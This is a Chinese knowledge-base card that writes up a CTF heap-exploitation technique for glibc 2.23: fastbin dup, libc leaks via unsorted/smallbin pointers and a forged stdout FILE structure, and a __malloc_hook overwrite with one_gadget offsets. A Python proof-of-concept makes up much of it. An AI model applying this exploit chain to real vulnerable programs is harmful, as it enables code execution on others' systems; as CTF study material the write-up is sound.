---
id: ctf-pwn-weapon-fastbin-unsorted-smallbin-stdout-leak-mallochook-onegadget
title: 菜单堆题两条 libc 泄漏路线：伪造 0x80 chunk 入 unsorted 让 fd 带 libc／scanf 大输入临时 malloc(0x400) 把 fastbin 挤进 smallbin → 改 stdout FILE 泄漏 → fastbin dup 打 __malloc_hook 为 one_gadget
type: scenario
domain: ctf
path: ctf/pwn
technique: fastbin-dup-unsorted-smallbin-stdout-leak-mallochook-onegadget
tags:
- ctf
- pwn
- heap
- fastbin
- unsorted-bin
- smallbin
- stdout-leak
- malloc-hook
- one-gadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1288
  verified_at: '2026-12-15T05:27:19+08:00'
  notes: 已对照原文两条 exp 核对；修正别名 one_gadget 偏移为 0xf02a4/0xf1147 与 glibc 版本表述（2.23 系）；未本机复现。
url: /docs/ctf/pwn/ctf-pwn-weapon-fastbin-unsorted-smallbin-stdout-leak-mallochook-onegadget/
draft: false
kb_aliases:
- 伪造大 chunk 取 libc 地址
- scanf 大输入挤 fastbin 进 smallbin
- stdout FILE 泄漏 libc
- fastbin dup __malloc_hook
- one_gadget 0xf02a4/0xf1147
---

## 一句话结论

没有直接输出、只有一个堆菜单（new/free/edit）的 64 位题，两种造 libc 泄漏的路子：① 造一个 ≥0x80 的 fake chunk 并 free，让它进 unsorted bin，fd 写成 libc 指针，再借 fastbin dup 改写 stdout 的 FILE 结构（`_IO_2_1_stdout_` 置 0xfbad1887 等）把 libc 地址打出来；② 趁 scanf 读入超长输入会临时 malloc(0x400) 的时机，把已有 fastbin 挤进 smallbin 同样获得 libc 地址。泄漏后 fastbin dup 把 fastbin fd 指向 `__malloc_hook-0x23`（找 `0x7f` 对齐），写入 one_gadget（0xf02a4 或 0xf1147）触发拿 shell。

## 原理

- **fastbin dup**：free A→B→A 后 fastbin 链表成环，可连续 malloc 同一地址两次（double alloc），实现任意地址分配（写 target）：
  - exp1：`add(0x18)`×2 → `free 0,1,0,1` → `add(0x18,0,"\x50")` → 等。
- **path 1（unsorted fd）**：`free` 一个非 fastbin 尺寸（≥0x80）chunk 后 fd/bk 被写成 libc main_arena 附近地址。原文 `edit(2, p64(0)+p64(0x91))` 改 size 后 `free(0)` 让 0x60 chunk 被视作 0x90 进入 unsorted；接着通过 fastbin 复用把 stdout 的 FILE 结构改造成 0xfbad… 形态让 `puts/printf` 打出 libc 地址（`p.read(6)` 取低 6 字节）。
- **path 2（scanf 0x400 smallbin）**：向 `scanf("%s", …)` 输入 0x1000 长串时 glibc 会临时 malloc(0x400)；若此时 fastbin 里还留着 chain，malloc（large/small）会先把 fastbin 合并排序到 smallbin，链上的 chunk 获得 libc 指针（fd/bk）。exp2 之后用 `create(7,0x60,"\x00"*0x33+file_struct)` 改 stdout 泄漏。
- **stdout FILE 结构泄漏**：伪造 `file_struct = p64(0xfbad1887)+p64(0)*3+"\x58"`（无 ptr 时用 `\x00`*0x33 定位），把 stdout 的 flags 置为可泄漏态，读回后 `u64(p.recvuntil("\x00")) - libc.symbols["_IO_2_1_stdout_"] - 131` 得 libc 基址。
- **__malloc_hook + one_gadget**：malloc 会读 `__malloc_hook`；用 fastbin dup 把 chunk 分配在 `__malloc_hook-0x23`（该处附近有 0x7f 字节能被当 size 字段通过检查），写入 one_gadget 地址（0xf02a4 或 0xf1147），下一次 malloc 触发。
- **为什么成立**：无输出题难以直接泄漏 libc → 通过 glibc 内部结构（unsorted fd、smallbin、stdout FILE）把指针暴露；fastbin dup 提供无泄漏下的任意地址写。

## 触发条件

- 64 位堆菜单题，有 malloc/free 与 edit，能控制 chunk 内容。
- glibc 2.23 系（无 tcache 干扰 fastbin dup；one_gadget 偏移 0xf02a4/0xf1147 对应 2.23；`__malloc_hook` 可用）。
- 可以 fastbin dup（free 检查仅查 top）。
- 程序 stdout 可被攻击者改写并触发输出（puts/printf/exit 刷新）。

## 利用步骤

1. path 1：add(0x18)×2、add(0x60)×4 → free 0,1,0,1 → add(0x18,0,"\x50") 构造 fastbin dup；
2. edit(2, p64(0)+p64(0x91)) 后 free(0) 造 unsorted；再 add(0x60,0,'\xdd\x25') 等把指针落到伪造 stdout 位置；
3. 向 stdout 写 `file_struct` 结构，读回 libc 地址 `base=...`；
4. fastbin dup 把 fd 指到 `libc.sym['__malloc_hook']+base-35`；add 两次后在 chunk 写入 one_gadget（0xf02a4）；
5. 触发 malloc（menu 里 add/`recv`）→ 拿 shell。
   path 2：create(0x60)×3 → delete(0),(1) → `p.sendline("1"*0x1000)` 让 scanf 触发 malloc(0x400) → smallbin 获得 libc → 用 file_struct 泄漏 → `__malloc_hook-0x23` + one_gadget 0xf1147。

## PoC

```python
# 原文 path 1 关键片段
add(0x18,0); add(0x18,1)
add(0x60,2,p64(0)+p64(0x21)+'\x00'*0x18+p64(0x21)*5)
add(0x60,3,p64(0x21)*12); add(0x60,4); add(0x60,5)
free(0); free(1); free(0); free(1)
add(0x18,0,"\x50"); add(0x18,0,'\x00'*8); add(0x18,0,"A"); add(0x18,0,'GET')
edit(2, p64(0)+p64(0x91)); free(0)
add(0x18,0); add(0x60,0,'\xdd\x25')
free(2); free(5); free(2); free(5)
add(0x60,4,'\x70'); add(0x60,0); add(0x60,0); add(0x60,0)
add(0x60,0,'\x00'*(0x40+3-0x10)+p64(0x1800)+'\x00'*0x19)
p.read(0x40)
base = u64(p.read(6).ljust(8,'\x00')) - (0x7ffff7dd2600 - 0x7ffff7a0d000)
Add(0x60,0, p64(libc.sym['__malloc_hook']+base-35))
Add(0x60,0); Add(0x60,0)
Add(0x60,0, '\x00'*19 + p64(0xf02a4+base))
```

path 2 用 `file_struct = p64(0xfbad1887)+p64(0)*3+"\x58"`、`create(7,0x60,"\x00"*0x33+file_struct)` 泄漏后 `__malloc_hook-0x23` + `0xf1147`。

## 变体与关联

- fastbin dup 基础：[[ctf-pwn-double-free-funcptr-table-freehook]] 等库内多卡；stdout FILE 泄漏见 [[ctf-pwn-negative-index-pointer-array-stdout-freehook-system]]。
- 同类无输出堆题：[[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]]、[[ctf-pwn-snprintf-format-nul-bypass-tcache-stdout-malloc-hook]]。
- 边界：glibc ≥2.29 引入 tcache 与 `__malloc_hook` 清理（2.34 移除）；fastbin size 校验/`__malloc_hook` 检查会挡。

## 检测与防御

- 堆题防守：free 时校验 fd/bk、开启 tcache double-free 检查（2.29+）、`__malloc_hook` 移除（2.34+）。
- 现实利用：可打 FSOP（_IO_list_all / vtable）等新版路径。
